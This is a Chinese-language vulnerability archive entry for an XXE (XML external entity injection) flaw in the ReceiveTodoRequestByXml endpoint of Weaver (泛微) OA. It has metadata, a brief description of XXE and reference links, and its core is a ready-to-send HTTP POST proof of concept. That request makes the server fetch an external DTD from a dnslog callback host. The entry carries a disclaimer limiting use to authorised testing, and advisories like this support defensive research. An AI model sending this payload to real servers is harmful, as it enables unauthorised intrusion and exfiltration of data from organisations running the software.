---
title: 泛微OA ReceiveTodoRequestByXml XML实体注入漏洞
cve: ''
severity: 高危
type: XXE
vendor: 泛微
product: 泛微OA
published: '2025-01-10'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/c9800c9f-3311-4d1e-b2d4-ba694f72d05b
biupoc_url: https://poc.biu.life/ti/9UDHDbvgnP9-qM9RDHQOHevuR1cZXkP5Pi0fU0BJC8eb6A0bYeALBVxxmyra3jhrUr6wBj2YctY2Ao1ZkC6Sy8J16hvvtN_ps3S6chkzdNqF
references:
- https://mrxn.net/jswz/e-cology-ReceiveTodoRequestByXml-xmlToMap-XXE.html
- https://www.secevery.com/toBugInfo?id=1877617594108526594
- https://github.com/Mr-xn/Penetration_Testing_POC
- https://www.cnblogs.com/pursue-security/p/17677321.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEE-Cology%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3ReceiveCCRequestByXml%E5%AD%98%E5%9C%A8XXE%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/1899864.html
- https://mrxn.net/tag/%E6%B3%9B%E5%BE%AE
- https://github.com/dontian122/POC/blob/main/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEE-Cology%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3deleteRequestInfoByXml%E5%AD%98%E5%9C%A8XXE%E6%BC%8F%E6%B4%9E.md
---

# 泛微OA ReceiveTodoRequestByXml XML实体注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/9UDHDbvgnP9-qM9RDHQOHevuR1cZXkP5Pi0fU0BJC8eb6A0bYeALBVxxmyra3jhrUr6wBj2YctY2Ao1ZkC6Sy8J16hvvtN_ps3S6chkzdNqF) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：XXE
- **影响产品**：泛微OA
- **收录日期**：2025-01-10
- **PoC 状态**：Public

## 描述

XXE漏洞，即XML外部实体注入漏洞，是由于应用程序处理XML输入时，未正确配置或过滤外部实体引用导致的安全漏洞。攻击者可以通过构造恶意XML数据，导致服务器端信息泄露、拒绝服务攻击、远程代码执行等严重后果。

## PoC

```http
POST /rest/ofs/ReceiveTodoRequestByXml HTTP/1.1
Host: 
Content-Type: application/xml

<?xml version="1.0" encoding="utf-8"?>
<!DOCTYPE syscode SYSTEM "http://ReceiveTodoRequestByXml.xxxx.dnslog.pw/xxe">
<M><syscode>&send;</syscode></M>
```

独立文件：[`pocs/2025/2025_泛微oa-receivetodorequestbyxml-xml实体注入漏洞.http`](../../pocs/2025/2025_泛微oa-receivetodorequestbyxml-xml实体注入漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/c9800c9f-3311-4d1e-b2d4-ba694f72d05b
- https://mrxn.net/jswz/e-cology-ReceiveTodoRequestByXml-xmlToMap-XXE.html
- https://www.secevery.com/toBugInfo?id=1877617594108526594
- https://github.com/Mr-xn/Penetration_Testing_POC
- https://www.cnblogs.com/pursue-security/p/17677321.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEE-Cology%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3ReceiveCCRequestByXml%E5%AD%98%E5%9C%A8XXE%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/1899864.html
- https://mrxn.net/tag/%E6%B3%9B%E5%BE%AE
- https://github.com/dontian122/POC/blob/main/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEE-Cology%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3deleteRequestInfoByXml%E5%AD%98%E5%9C%A8XXE%E6%BC%8F%E6%B4%9E.md
